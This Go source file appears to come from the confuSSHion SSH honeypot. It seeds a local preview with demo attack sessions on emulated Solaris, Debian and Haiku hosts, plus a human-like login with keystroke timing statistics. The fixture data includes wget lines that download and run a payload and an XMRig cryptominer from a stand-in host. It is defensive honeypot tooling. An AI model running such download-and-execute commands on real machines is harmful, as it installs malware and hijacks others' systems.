package main

import (
	"context"
	"log"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

func seedDemoData(ctx context.Context, st *store.Store) {
	now := time.Now().UTC().Add(-20 * time.Minute)
	bundles := []ingest.SessionBundle{
		{
			Sensor:        "demo-solaris",
			SID:           "demo-sol-01",
			Env:           "solaris11",
			Hostname:      "sparky-t4",
			OS:            "Oracle Solaris 11.2",
			Arch:          "sparc64",
			User:          "root",
			AuthMethod:    "password",
			Password:      "123456",
			ClientVersion: "SSH-2.0-libssh2_1.8.0",
			RemoteAddr:    "203.0.113.42:51001",
			RemoteIP:      "203.0.113.42",
			LocalAddr:     "10.0.0.1:22",
			StartTime:     now,
			EndTime:       now.Add(14 * time.Second),
			RXBytes:       392,
			TXBytes:       1840,
			LLMCalls:      1,
			Events: []ingest.Event{
				{
					TS:     now,
					Kind:   "login",
					Output: "Last login: Fri Dec  4 22:01:12 2026 from 203.0.113.42\nOracle Corporation      SunOS 5.11      11.2    June 2014\n",
				},
				{
					TS:       now.Add(2 * time.Second),
					Kind:     "cmd",
					Input:    "uname -m; lscpu; apt-get install -y curl",
					Output:   "sun4v\n-bash: lscpu: command not found\n-bash: apt-get: command not found\n",
					ExitCode: 127,
				},
				{
					TS:       now.Add(6 * time.Second),
					Kind:     "cmd",
					Input:    "wget http://198.51.100.9/x86_64 -O /tmp/.x && chmod +x /tmp/.x && /tmp/.x",
					Output:   "HTTP request sent, awaiting response... 404 Not Found\n",
					ExitCode: 1,
				},
			},
			AuthAttempts: []ingest.AuthAttempt{
				{
					LocalID: 1, TS: now.Add(-3 * time.Second), RemoteIP: "203.0.113.42",
					User: "root", Method: "password", Secret: "toor", Accepted: false,
				},
				{
					LocalID: 2, TS: now.Add(-1 * time.Second), RemoteIP: "203.0.113.42",
					User: "root", Method: "password", Secret: "123456", Accepted: true,
				},
			},
		},
		{
			Sensor:        "demo-debian",
			SID:           "demo-deb-01",
			Env:           "debian-riscv",
			Hostname:      "rv64-01",
			OS:            "Debian GNU/Linux 13",
			Arch:          "riscv64",
			User:          "root",
			AuthMethod:    "password",
			Password:      "123456",
			ClientVersion: "SSH-2.0-libssh2_1.8.0",
			RemoteAddr:    "203.0.113.42:51002",
			RemoteIP:      "203.0.113.42",
			LocalAddr:     "10.0.0.2:22",
			StartTime:     now.Add(4 * time.Minute),
			EndTime:       now.Add(4*time.Minute + 22*time.Second),
			RXBytes:       520,
			TXBytes:       2410,
			LLMCalls:      2,
			Events: []ingest.Event{
				{TS: now.Add(4 * time.Minute), Kind: "login", Output: "Linux rv64-01 6.12.0-riscv64 #1 SMP Debian\n"},
				{
					TS:     now.Add(4*time.Minute + 1*time.Second),
					Kind:   "cmd",
					Input:  "uname -a",
					Output: "Linux rv64-01 6.12.0 riscv64 GNU/Linux\n",
				},
				{
					TS:     now.Add(4*time.Minute + 4*time.Second),
					Kind:   "cmd",
					Input:  "cat /proc/cpuinfo | grep processor | wc -l",
					Output: "4\n",
				},
				{
					TS:       now.Add(4*time.Minute + 9*time.Second),
					Kind:     "cmd",
					Input:    "wget http://198.51.100.9/xmrig -O /tmp/.m && chmod +x /tmp/.m && /tmp/.m",
					Output:   "/tmp/.m: cannot execute binary file: Exec format error\n",
					ExitCode: 126,
				},
			},
			Samples: []ingest.Sample{
				{
					TS:      now.Add(4*time.Minute + 10*time.Second),
					SHA256:  "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
					Size:    245760,
					Op:      "write",
					Path:    "/tmp/.m",
					Command: "wget http://198.51.100.9/xmrig -O /tmp/.m",
					Verdict: `{"status":"analyzed","severity":"hostile","reason":"XMRig cryptominer ELF"}`,
				},
			},
		},
		{
			Sensor:        "demo-haiku",
			SID:           "demo-haiku-01",
			Env:           "haiku",
			Hostname:      "shredder",
			OS:            "Haiku R1/beta5",
			Arch:          "x86_64",
			User:          "user",
			AuthMethod:    "password",
			Password:      "PleaseWork2026!",
			ClientVersion: "SSH-2.0-libssh2_1.8.0",
			RemoteAddr:    "203.0.113.42:51003",
			RemoteIP:      "203.0.113.42",
			LocalAddr:     "10.0.0.3:22",
			StartTime:     now.Add(8 * time.Minute),
			EndTime:       now.Add(8*time.Minute + 5*time.Second),
			Events: []ingest.Event{
				{TS: now.Add(8 * time.Minute), Kind: "login", Output: "Welcome to the Haiku shell.\n"},
				{
					TS:       now.Add(8*time.Minute + 1*time.Second),
					Kind:     "cmd",
					Input:    "systemctl status sshd",
					Output:   "bash: systemctl: command not found\n",
					ExitCode: 127,
				},
			},
		},
		demoHumanBundle(now),
	}
	for i := range bundles {
		if _, _, err := st.IngestSession(ctx, &bundles[i]); err != nil {
			log.Printf("seed demo %s: %v", bundles[i].SID, err)
		}
	}
	checkins := []ingest.Checkin{
		{
			Sensor:     "demo-solaris",
			Env:        "solaris11",
			Hostname:   "sparky-t4",
			OS:         "Oracle Solaris 11.2",
			Arch:       "sparc64",
			PublicHost: "203.0.113.10",
			SSHPort:    22,
			TelnetPort: 23,
		},
		{
			Sensor:     "demo-debian",
			Env:        "debian-riscv",
			Hostname:   "rv64-01",
			OS:         "Debian GNU/Linux 13",
			Arch:       "riscv64",
			PublicHost: "203.0.113.11",
			SSHPort:    22,
		},
	}
	for i := range checkins {
		if err := st.RecordCheckin(ctx, &checkins[i], time.Now().UTC()); err != nil {
			log.Printf("seed demo checkin %s: %v", checkins[i].Sensor, err)
		}
	}
	log.Printf("Seeded %d demo bot incidents for local preview", len(bundles))
}

func demoHumanBundle(now time.Time) ingest.SessionBundle {
	start := now.Add(12 * time.Minute)
	return ingest.SessionBundle{
		Sensor:        "demo-solaris",
		SID:           "demo-human-01",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "admin",
		AuthMethod:    "password",
		Password:      "hunter2",
		ClientVersion: "SSH-2.0-OpenSSH_9.9",
		RemoteAddr:    "198.51.100.77:58214",
		RemoteIP:      "198.51.100.77",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     start,
		EndTime:       start.Add(48 * time.Second),
		RXBytes:       78,
		TXBytes:       612,
		Keystrokes: &ingest.KeystrokeStats{
			TotalReads:           52,
			SingleCharReads:      51,
			Keystrokes:           51,
			Backspaces:           4,
			EditResumes:          2,
			BackspaceHesitations: 2,
			ArrowKeys:            3,
			TabKeys:              1,
			IKISamples:           44,
			MedianIKIMS:          195,
			MeanIKIMS:            248,
			StddevIKIMS:          142,
			CVMilli:              572,
			BurstPauses:          4,
			ThinkSamples:         4,
			MedianThinkMS:        3400,
		},
		SSHRequests: []ingest.SSHRequest{
			{TS: start, Type: "pty-req", Value: "term=xterm-256color width=148 height=42"},
			{TS: start.Add(16 * time.Second), Type: "window-change", Value: "width=162 height=46 pixel_width=0 pixel_height=0"},
		},
		Events: []ingest.Event{
			{TS: start, Kind: "login", Output: "Oracle Corporation      SunOS 5.11      11.2    June 2014\n"},
			{TS: start.Add(4 * time.Second), Kind: "cmd", Input: "sl", Output: "-bash: sl: command not found\n", ExitCode: 127},
			{TS: start.Add(6 * time.Second), Kind: "cmd", Input: "ls", Output: "migration_notes.txt  solaris_backup\n"},
			{TS: start.Add(14 * time.Second), Kind: "cmd", Input: "cat migration_notes.txt", Output: "SPARC T4-2 decommission scheduled Q2\n"},
			{TS: start.Add(27 * time.Second), Kind: "cmd", Input: "uname -a", Output: "SunOS sparky-t4 5.11 11.2 sun4v sparc sun4v\n"},
		},
	}
}
